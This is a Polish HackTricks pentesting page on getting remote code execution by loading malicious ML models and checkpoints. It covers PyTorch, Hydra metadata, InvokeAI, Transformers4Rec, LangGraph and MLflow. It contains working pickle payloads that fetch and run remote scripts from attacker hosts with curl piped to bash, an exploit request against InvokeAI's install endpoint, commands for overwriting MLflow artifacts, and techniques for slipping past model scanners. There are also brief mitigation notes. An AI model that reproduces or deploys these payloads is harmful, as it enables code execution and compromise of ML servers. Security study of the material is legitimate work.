# <span class="translation-source-anchor" id="models-rce"></span>Modele RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Ładowanie modeli do RCE

Modele uczenia maszynowego są zwykle udostępniane w różnych formatach, takich jak ONNX, TensorFlow, PyTorch itd. Modele te można wczytać na komputerach programistów lub do systemów produkcyjnych, aby z nich korzystać. Zazwyczaj modele nie powinny zawierać złośliwego kodu, ale w niektórych przypadkach model może służyć do wykonania dowolnego kodu w systemie — jako zamierzona funkcja lub z powodu luki w bibliotece wczytującej modele.

Poniższa tabela przedstawia przykładowe luki z tej kategorii:

| **Framework / narzędzie**        | **Luka (CVE, jeśli dostępny)**                                                    | **Wektor RCE**                                                                                                                           | **Źródła**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Niezabezpieczona deserializacja w* `torch.load` **(CVE-2025-32434)**                                                              | Złośliwy obiekt pickle w punkcie kontrolnym modelu prowadzi do wykonania kodu (z pominięciem zabezpieczenia `weights_only`)                                        | |
| PyTorch **TorchServe**      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF i pobranie złośliwego modelu powodują wykonanie kodu; RCE przez deserializację w Javie w interfejsie API zarządzania                                        | |
| **NVIDIA Merlin Transformers4Rec** | Niebezpieczna deserializacja punktu kontrolnego przez `torch.load` **(CVE-2025-23298)**                                           | Niezaufany punkt kontrolny uruchamia reduktor pickle podczas `load_model_trainer_states_from_checkpoint` → wykonanie kodu w procesie roboczym ML            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (mechanizmy punktów kontrolnych SQLite/Redis) | SQLi i niebezpieczny mechanizm obsługi rozszerzeń MessagePack **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | Kontrolowany przez użytkownika klucz `filter` wstrzykuje składnię SQL/ścieżki JSON, `UNION SELECT` tworzy fałszywy wiersz punktu kontrolnego, a następnie deserializacja `msgpack` importuje i wywołuje wybrany przez atakującego kod w Pythonie | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (niebezpieczny YAML) <br> **CVE-2024-3660** (warstwa Lambda w Keras)                                                      | Wczytanie modelu z YAML używa `yaml.unsafe_load` (wykonanie kodu) <br> Wczytanie modelu z warstwą **Lambda** uruchamia dowolny kod Pythona          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (parsowanie TFLite)                                                                                          | Spreparowany model `.tflite` wywołuje przepełnienie liczby całkowitej → uszkodzenie sterty (potencjalne zdalne wykonanie kodu)                                                      | |
| **Scikit-learn** (język Python)   | **CVE-2020-13092** (joblib/pickle)                                                                                           | Wczytanie modelu za pomocą `joblib.load` wykonuje pickle z ładunkiem `__reduce__` atakującego                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (niebezpieczne `np.load`) *sporne*                                                                              | Domyślnie `numpy.load` dopuszczał tablice obiektów serializowane za pomocą pickle – złośliwy plik `.npy/.npz` wywołuje wykonanie kodu                                            | |
| **ONNX / środowisko uruchomieniowe ONNX**     | **CVE-2022-25882** (przejście przez katalogi) <br> **CVE-2024-5187** (przejście przez katalogi w archiwum tar)                                                    | Ścieżka do zewnętrznych wag modelu ONNX może wyjść poza katalog (odczyt dowolnych plików) <br> Złośliwe archiwum tar z modelem ONNX może nadpisać dowolne pliki (prowadząc do zdalnego wykonania kodu) | |
| ONNX Runtime (ryzyko projektowe)  | *(brak CVE)* operatory niestandardowe ONNX / przepływ sterowania                                                                                    | Model z niestandardowym operatorem wymaga wczytania natywnego kodu atakującego; złożone grafy modelu mogą nadużywać logiki, aby wykonywać niezamierzone obliczenia   | |
| **Serwer NVIDIA Triton**    | **CVE-2023-31036** (przejście przez katalogi)                                                                                          | Użycie interfejsu API wczytywania modeli przy włączonej opcji `--model-control` umożliwia przejście przez katalogi przy użyciu ścieżek względnych w celu zapisu plików (np. nadpisanie `.bashrc` w celu zdalnego wykonania kodu)    | |
| **GGML (format GGUF)**      | **CVE-2024-25664 … 25668** (wiele przepełnień sterty)                                                                         | Nieprawidłowo sformatowany plik modelu GGUF powoduje przepełnienia bufora sterty w parserze, umożliwiając wykonanie dowolnego kodu w systemie ofiary                     | |
| **Keras (starsze formaty)**   | *(Brak nowych CVE)* Starszy model Keras H5                                                                                         | Złośliwy model HDF5 (`.h5`) z kodem w warstwie Lambda nadal wykonuje się podczas wczytywania (tryb safe_mode w Keras nie obejmuje starego formatu — „atak przez obniżenie wersji”). | |
| **Inne** (ogólne)        | *Wada projektowa* — serializacja Pickle                                                                                         | Wiele narzędzi ML (np. formaty modeli oparte na pickle, Python `pickle.load`) wykonuje dowolny kod osadzony w plikach modeli, o ile nie zastosowano zabezpieczeń. | |
| **NeMo / uni2TS / FlexTok (Hydra)** | Niezaufane metadane przekazane do `hydra.utils.instantiate()` **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Kontrolowane przez atakującego metadane/konfiguracja modelu ustawiają `_target_` na dowolną funkcję wywoływalną (np. `builtins.exec`) → zostaje ona wykonana podczas wczytywania, nawet przy użyciu „bezpiecznych” formatów (`.safetensors`, `.nemo`, repozytoryjnego `config.json`) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

Ponadto istnieją modele oparte na Python pickle, takie jak te używane przez [PyTorch](https://github.com/pytorch/pytorch/security), których można użyć do wykonania dowolnego kodu w systemie, jeśli nie zostaną wczytane z opcją `weights_only=True`. Dlatego każdy model oparty na pickle może być szczególnie podatny na tego typu ataki, nawet jeśli nie został wymieniony w powyższej tabeli.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Omijanie statycznych kontroli dla punktów kontrolnych opartych na pickle

Ścieżka wczytywania modelu, która wywołuje nieograniczone `pickle.load()`, `joblib.load()` lub `torch.load(..., weights_only=False)`, jest punktem wykonania kodu, a nie tylko parserem.<sup>[[22]](#references)</sup> W PyTorch 2.6, `torch.load()` domyślnie używa `weights_only=True`, gdy nie podano niestandardowego modułu pickle; poniższe przykłady wymagają nieograniczonego mechanizmu wczytywania albo aplikacji, która wyłącza to zabezpieczenie, aby wczytać nieobsługiwany obiekt.<sup>[[4]](#references)</sup> Czysty wynik skanowania statycznego nie zmienia tej granicy.<sup>[[21]](#references)</sup>

Zobacz [deserializację Python pickle](../pentesting-web/deserialization/#pickle), aby poznać podstawowy mechanizm `__reduce__`, oraz [listę dozwolonych importów ML w Fickling](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling), aby zapoznać się z kontrolami importów w czasie działania.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Zarejestruj funkcję wywoływalną, a następnie rozwiąż jej odwołanie za pomocą `EXT2`

Pickle może wywołać `copyreg.add_extension` za pośrednictwem `REDUCE`, rejestrując parę moduł/nazwa pod wybranym przez atakującego numerycznym kodem rozszerzenia. Późniejszy `EXT2` rozwiązuje ten kod do funkcji wywoływalnej, którą może wywołać kolejne `REDUCE`. Kluczowa funkcja wywoływalna nie jest więc argumentem instrukcji `GLOBAL` ani `STACK_GLOBAL`. Binarly zademonstrowało to na przykładzie `multiprocessing.util.spawnv_passfds`; cztery z pięciu ocenianych skanerów tego nie wykryły, a SaferPickle je wykrył. Modyfikacja rejestru i rozwiązywanie odwołania przez `EXT2` odbywają się w ramach tej samej operacji deserializacji.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

To szkic sekwencji kodów operacji, a nie kompletny punkt kontrolny: zewnętrzny mechanizm wczytywania musi akceptować otaczający strumień pickle. Skaner, który wyszukuje niebezpieczne obiekty wywoływalne tylko w operandach `GLOBAL`, przeoczy późniejsze wyszukiwanie; skaner bez obsługi `EXT2` może zakończyć działanie przed wydaniem werdyktu. Ścisła lista dozwolonych elementów może mimo to odrzucić samo `copyreg.add_extension`.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Ukryj typy konstruowanych obiektów kodu za zwykłymi funkcjami

Inny łańcuch pickle może uzyskać `FunctionType` z `type(copy.copy)` oraz `CodeType` z `type(copy.copy.__code__)`, a następnie skonstruować obiekt kodu z podanego kodu bajtowego, opakować go jako funkcję i wywołać. Opublikowany wariant uzyskuje `__code__` za pośrednictwem `operator.methodcaller('__getattribute__', '__code__')`, więc pickle nie musi importować żadnego z tych konstruktorów z nazwy. Układ pól `CodeType(...)` i kod bajtowy są specyficzne dla wersji CPythona; ładunek przygotowany dla innego interpretera może zawieść przed wykonaniem. SaferPickle nadal oznaczył zademonstrowany przykład, ale obniżył jego kategorię do `suspicious`; pozostałe cztery oceniane skanery go przeoczyły.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Uruchom drugie wczytywanie modelu z argumentu pickle

Zewnętrzny pickle może wywołać `torch.storage._load_from_bytes`, przekazując jako argument dostarczony przez atakującego zserializowany model. Ta funkcja wywołuje `torch.load(io.BytesIO(b), weights_only=False)`, więc zagnieżdżony model jest deserializowany bez ograniczenia weights-only, mimo że skaner kodów operacji na najwyższym poziomie widzi jedynie bajty przekazane do jednego obiektu wywoływalnego. Zewnętrzne wczytanie nadal musi dopuszczać ten obiekt wywoływalny; `weights_only=True` nie sprawia automatycznie, że zewnętrzny pickle go zaakceptuje. Skanery, które nie analizują rekurencyjnie zagnieżdżonych bajtów, mogą przeoczyć wewnętrzny łańcuch `GLOBAL`/`REDUCE`.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Rozwiąż nazwę modułu z przestarzałego pickle podczas wczytywania

W przypadku protokołów pickle starszych niż 3 domyślne ustawienie Pythona `fix_imports=True` mapuje odwołanie `GLOBAL` do `commands.run` na `subprocess.run` za pośrednictwem `_compat_pickle.IMPORT_MAPPING`. Dlatego skaner porównujący dosłowny ciąg nazwy modułu z listą blokowanych elementów `subprocess` może przeoczyć obiekt wywoływalny używany w czasie działania. Wymaga to programu wczytującego, który zachowuje mapowanie zgodności i akceptuje wynikowe argumenty wywołania.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Przekieruj punkt kontrolny w formacie innym niż ZIP poza skaner przeznaczony wyłącznie dla ZIP

Wybór formatu może zawieść niezależnie od analizy kodów operacji: Binarly ustaliło, że ModelScan 0.8.8 kierował pliki `.bin`, `.pt`, `.pth` i `.ckpt` do skanera PyTorch przeznaczonego dla ZIP i pomijał strumień pickle inny niż ZIP, zamiast przekazać go do skanera zwykłych plików pickle. Opisano też przestarzały układ modelu TAR, który akceptuje `torch.load()`, ale którego nie analizowały ModelScan ani JFrog. Są to luki specyficzne dla wersji skanerów, a nie cecha wszystkich skanerów modeli.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Wykonaj kod, zanim parser statyczny dotrze do nieprawidłowego końca

Skaner, który w całości przechodzi przez pickle za pomocą `pickletools.genops()`, może zgłosić wyjątek przy uciętym kodzie operacji występującym po prawidłowym `REDUCE`. Unpickler bez ograniczeń wywołał już obiekt wywoływalny, zanim natrafił na ten koniec, nawet jeśli całe wczytywanie zakończy się później wyjątkiem. W zgłoszonym przykładzie bezpośrednio po wykonującym się `REDUCE` umieszczono ucięty `BINUNICODE`, przez co `pickletools.genops()` zgłosił błąd, mimo że wcześniej doszło do efektu ubocznego w postaci zapisu pliku. Omija skaner tylko wtedy, gdy uzna błąd parsowania za brak zagrożenia lub pominie plik. Jest przydatne tylko wtedy, gdy efekt uboczny ma znaczenie bez pomyślnego zwrócenia modelu; cel wymagający zakończonego ładowania może odrzucić artefakt.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Metadane Hydra → RCE (działa nawet z safetensors)

`hydra.utils.instantiate()` importuje i wywołuje dowolny element `_target_` zapisany jako ścieżka z kropkami w obiekcie konfiguracji/metadanych. Gdy biblioteki takie jak Hugging Face Transformers przekazują **niezaufane metadane modelu** do `instantiate()`, atakujący może dostarczyć funkcję wywoływalną i argumenty, które zostaną natychmiast wykonane podczas ładowania modelu (bez potrzeby użycia pickle).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Przykładowy ładunek (działa w `.nemo` `model_config.yaml`, `config.json` repozytorium lub `__metadata__` w `.safetensors`):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Najważniejsze informacje:
- Wywoływane przed inicjalizacją modelu w NeMo `restore_from/from_pretrained`, koderach Hugging Face uni2TS i programach ładujących FlexTok.
- Bloklista ciągów znaków Hydra może zostać ominięta za pomocą alternatywnych ścieżek importu (np. `enum.bltns.eval`) lub nazw rozwiązywanych przez aplikację (np. `nemo.core.classes.common.os.system` → `posix`).<sup>[[14]](#references)</sup>
- FlexTok parsuje również metadane zapisane jako ciągi znaków za pomocą `ast.literal_eval`, co umożliwia atak DoS (nadmierne zużycie procesora/pamięci) przed wywołaniem Hydra.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 RCE w InvokeAI przez `torch.load` (CVE-2024-12029)

`InvokeAI` to popularny interfejs internetowy typu open source dla Stable-Diffusion. Wersje **5.3.1 – 5.4.2** udostępniają punkt końcowy REST `/api/v2/models/install`, który pozwala użytkownikom pobierać i ładować modele z dowolnych adresów URL.<sup>[[1]](#references)</sup>

Wewnętrznie punkt końcowy ostatecznie wywołuje:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Gdy dostarczony plik jest **punktem kontrolnym PyTorch (`*.ckpt`)**, `torch.load` wykonuje **deserializację pickle**.  Ponieważ zawartość pochodzi bezpośrednio z adresu URL kontrolowanego przez użytkownika, atakujący może umieścić w punkcie kontrolnym złośliwy obiekt z własną metodą `__reduce__`; metoda ta zostaje wykonana **podczas deserializacji**, co prowadzi do **zdalnego wykonania kodu (RCE)** na serwerze InvokeAI.

Luka otrzymała oznaczenie **CVE-2024-12029** (CVSS 9.8, EPSS 61.17 %).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Opis krok po kroku wykorzystania luki

1. Utwórz złośliwy punkt kontrolny:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Umieść plik `payload.ckpt` na kontrolowanym przez siebie serwerze HTTP (np. `http://ATTACKER/payload.ckpt`).
3. Wywołaj podatny punkt końcowy (uwierzytelnianie nie jest wymagane):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. Gdy InvokeAI pobiera plik, wywołuje `torch.load()` → uruchamia się gadżet `os.system`, a atakujący uzyskuje możliwość wykonywania kodu w kontekście procesu InvokeAI.

Gotowy exploit: moduł **Metasploit** `exploit/linux/http/invokeai_rce_cve_2024_12029` automatyzuje cały proces.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>Warunki

•  InvokeAI 5.3.1–5.4.2 (domyślna wartość flagi skanowania: **false**)
•  Dostępny dla atakującego endpoint `/api/v2/models/install`
•  Proces ma uprawnienia do wykonywania poleceń powłoki

#### <span class="translation-source-anchor" id="mitigations"></span>Środki zaradcze

* Zaktualizuj do **InvokeAI ≥ 5.4.3** — poprawka domyślnie ustawia `scan=True` i skanuje w poszukiwaniu złośliwego oprogramowania przed deserializacją.<sup>[[2]](#references)</sup>
* W przypadku słowników stanu zawierających tensory użyj udokumentowanego interfejsu API `torch.load(file, weights_only=True)`.<sup>[[26]](#references)</sup> Ogranicza to możliwości deserializacji, ale nie zapobiega atakom typu DoS.<sup>[[4]](#references)</sup>
* Wymuszaj stosowanie list dozwolonych / podpisów dla źródeł modeli i uruchamiaj usługę z minimalnymi uprawnieniami.

> ⚠️ Pamiętaj, że **każdy** format oparty na Python pickle (w tym wiele plików `.pt`, `.pkl`, `.ckpt`, `.pth`) jest z natury niebezpieczny do deserializacji, jeśli pochodzi z niezaufanego źródła.

---

W starszych wersjach InvokeAI działających za odwrotnym serwerem proxy dodaj te reguły do istniejącej lokalizacji proxy instalacji modeli. Nginx zatrzymuje się na pierwszej pasującej regule, dlatego lista dozwolonych adresów CI musi znajdować się przed `deny all`; w odwrotnej kolejności zablokuje również klientów CI.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 RCE w NVIDIA Merlin Transformers4Rec przez niebezpieczne `torch.load` (CVE-2025-23298)

Transformers4Rec firmy NVIDIA (część Merlin) udostępniał niebezpieczny mechanizm wczytywania checkpointów, który bezpośrednio wywoływał `torch.load()` dla ścieżek podanych przez użytkownika. Ponieważ `torch.load` korzysta z mechanizmu `pickle` w Pythonie, checkpoint kontrolowany przez atakującego może podczas deserializacji wykonać dowolny kod za pośrednictwem funkcji redukującej.<sup>[[5]](#references)</sup>

Podatna ścieżka (przed poprawką): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Dlaczego prowadzi to do RCE: W Python pickle obiekt może definiować funkcję redukującą (`__reduce__`/`__setstate__`), która zwraca wywoływalny obiekt i argumenty. Wywoływany obiekt jest uruchamiany podczas odpakowywania. Jeśli taki obiekt znajduje się w checkpoincie, jego kod wykona się, zanim zostaną użyte jakiekolwiek wagi.

Minimalny przykład złośliwego checkpointu:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Wektory dostarczenia i zasięg potencjalnych szkód:
- Zainfekowane checkpointy/modele udostępniane za pośrednictwem repozytoriów, zasobników lub rejestrów artefaktów
- Zautomatyzowane potoki wznawiania/wdrażania, które automatycznie wczytują checkpointy
- Kod jest wykonywany wewnątrz procesów roboczych do trenowania/wnioskowania, często z podwyższonymi uprawnieniami (np. jako root w kontenerach)

Poprawka: zatwierdzenie [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) zastąpiło bezpośrednie wywołanie `torch.load()` ograniczonym deserializatorem z listą dozwolonych typów, zaimplementowanym w `transformers4rec/utils/serialization.py`. Nowy mechanizm wczytywania weryfikuje typy/pola i zapobiega wywoływaniu dowolnych funkcji podczas wczytywania.<sup>[[7]](#references)</sup>

Zalecenia dotyczące ochrony przed zagrożeniami specyficznymi dla checkpointów PyTorch:
- Nie odpakowuj danych z niezaufanych źródeł. W miarę możliwości wybieraj formaty niewykonujące kodu, takie jak [Safetensors](https://huggingface.co/docs/safetensors/index) lub ONNX.
- Jeśli musisz używać serializacji PyTorch, upewnij się, że ustawiono `weights_only=True` (obsługiwane w nowszych wersjach PyTorch), albo użyj niestandardowego mechanizmu odpakowywania z listą dozwolonych typów, podobnego do poprawki Transformers4Rec.<sup>[[4]](#references)</sup>
- Weryfikuj pochodzenie/podpisy modeli i uruchamiaj deserializację w piaskownicy (seccomp/AppArmor; użytkownik bez uprawnień roota; ograniczony system plików i brak wychodzących połączeń sieciowych).
- Monitoruj nieoczekiwane procesy potomne uruchamiane przez usługi ML podczas wczytywania checkpointów; śledź użycie `torch.load()`/`pickle`.

Odnośniki do POC oraz podatnej wersji i poprawki:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Podatny loader przed poprawką: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- POC złośliwego punktu kontrolnego: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Loader po poprawce: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Przykład – tworzenie złośliwego modelu PyTorch

- Utwórz model:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Załaduj model:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Deserializacja w Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

Tencent FaceDetection-DSFD udostępnia punkt końcowy `resnet`, który deserializuje dane kontrolowane przez użytkownika. ZDI potwierdziło, że zdalny napastnik może nakłonić ofiarę do załadowania złośliwej strony/pliku, spowodować przesłanie przez nią spreparowanego serializowanego obiektu do tego punktu końcowego i wywołać deserializację z uprawnieniami `root`, co prowadzi do pełnego przejęcia systemu.

Przebieg exploita przypomina typowe nadużycie pickle:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Każdy gadżet dostępny podczas deserializacji (konstruktory, `__setstate__`, wywołania zwrotne frameworka itp.) można wykorzystać w ten sam sposób, niezależnie od tego, czy dane przesłano przez HTTP, WebSocket, czy jako plik umieszczony w monitorowanym katalogu.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>SQLi w mechanizmie punktów kontrolnych LangGraph → RCE przez MessagePack

Ten łańcuch ataku jest interesujący, ponieważ napastnik **nie musi przesyłać złośliwego pliku modelu**. Zamiast tego aplikacja udostępnia **API trwałego przechowywania stanu agenta AI** (`get_state_history(..., filter=...)`), a dane wejściowe użytkownika trafiają do kreatora zapytań mechanizmu punktów kontrolnych.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. Strukturalne SQLi w filtrach metadanych

Podatny wzorzec SQLite wyglądał tak:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

Wartość jest później wiązana jako parametr, ale `query_key` jest łączony z **ścieżką JSON**, więc `'` wewnątrz klucza słownika wydostaje się z `'$.{query_key}'` i umożliwia wstrzyknięcie SQL. Ta sama zasada dotyczy **ścieżek JSON, identyfikatorów, operatorów, `LIMIT` i pól TTL**: symbole zastępcze chronią tylko wartości, a nie składnię strukturalną zapytania.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` może kierować do dalszych punktów podatnych na atak, nie tylko służyć kradzieży danych

Zapytanie zwraca `type` i serializowane bajty `checkpoint`, które są później wykorzystywane jako:

```python
self.serde.loads_typed((type, checkpoint))
```

Oznacza to, że SQLi w klauzuli `WHERE` może wstrzyknąć **fałszywy wiersz wyniku**:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Jeśli dalszy kod analizuje, deserializuje, zapisuje lub wykonuje dowolną wybraną kolumnę, prześledź te kolumny do punktów ich wykorzystania. W tym przypadku fałszywy wiersz zmienia SQLi w **deserializację kontrolowaną przez napastnika**.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Niebezpieczne procedury obsługi rozszerzeń MessagePack są odpowiednikiem gadżetów kodu

Ścieżka `msgpack` w LangGraph używała niestandardowej procedury obsługi rozszerzeń, która rozpakowywała zagnieżdżoną krotkę i wykonywała:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Obiekt rozszerzenia MessagePack zakodowany jako coś równoważnego `("os", "system", "id > /tmp/pwned")` importuje więc `os`, rozpoznaje `system` i uruchamia polecenie. Podczas przeglądu frameworków AI sprawdzaj **niestandardowe mechanizmy odtwarzania obiektów MessagePack/JSON/pickle** pod kątem dynamicznego importowania, refleksji lub dowolnego wywoływania funkcji.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Praktyczny wzorzec audytu frameworków agentów

Sprawdź wszystkie dane wejściowe kontrolowane przez użytkownika, które trafiają do:
- interfejsów API do przeglądania historii stanu, pamięci, odtwarzania i list punktów kontrolnych
- strukturalnych konstruktorów filtrów generujących SQL lub fragmenty zapytań Redis
- niestandardowych deserializatorów (`pickle`, `msgpack`, funkcje obsługi obiektów `json`, konstruktory YAML)
- ścieżek odzyskiwania, które ufają wierszom zwróconym przez warstwę trwałego przechowywania

Ten konkretny łańcuch ataku dotyczył wdrożeń LangGraph hostowanych samodzielnie, korzystających z punktów kontrolnych **SQLite** lub **Redis** , gdy niezaufani użytkownicy mogli kontrolować `filter`. W ujawnieniu wskazano następujące poprawione wersje: `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` i `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>Nadpisanie artefaktu MLflow PyFunc prowadzące do RCE przez pickle

PyFunc MLflow utworzony na podstawie `PythonModel` może przechowywać serializowany obiekt jako `python_model.pkl`. Metadane modelu wskazują `mlflow.pyfunc.model` jako moduł ładujący, a implementacja MLflow używa tej nazwy pliku dla zapisanego modelu Python. W rezultacie dostęp do zapisu w magazynie artefaktów może umożliwić wykonanie kodu w innej aplikacji, która później załaduje model.<sup>[[17]](#references)[[18]](#references)</sup>

Przydatny łańcuch ataku to **uprawnienia do zapisu artefaktów → zastąpienie pliku pickle → wymuszenie ponownego załadowania go przez komponent wykonujący inferencję**. W przypadku eksperymentu korzystającego z głównej ścieżki `mlflow-artifacts:/...` obsługiwanej przez proxy ustal ścieżki do eksperymentu, przebiegu i artefaktu modelu. Serwer śledzenia udostępnia metody `GET` i `PUT` na `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

Minimalny obiekt redukujący może wykonać polecenie natychmiast po odserializowaniu artefaktu przez odbiorcę. Wygenerowanie ładunku w wersji Pythona zadeklarowanej w `MLmodel` pozwala uniknąć problemów ze zgodnością.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Uruchom operację, która **ładuje istniejący model**, na przykład predykcję, ocenianie lub wdrożenie. Nie rozpoczynaj od ponownego trenowania, ponieważ może ono zastąpić złośliwy artefakt nowym modelem. Błąd aplikacji nie wyklucza wykorzystania podatności: obiekt redukujący zwraca kod zakończenia polecenia w postaci liczby całkowitej zamiast użytecznego modelu. Zacznij od możliwego do zaobserwowania efektu ubocznego, takiego jak żądanie ICMP lub wywołanie zwrotne HTTP, a następnie zastąp go docelowym ładunkiem.<sup>[[20]](#references)</sup>

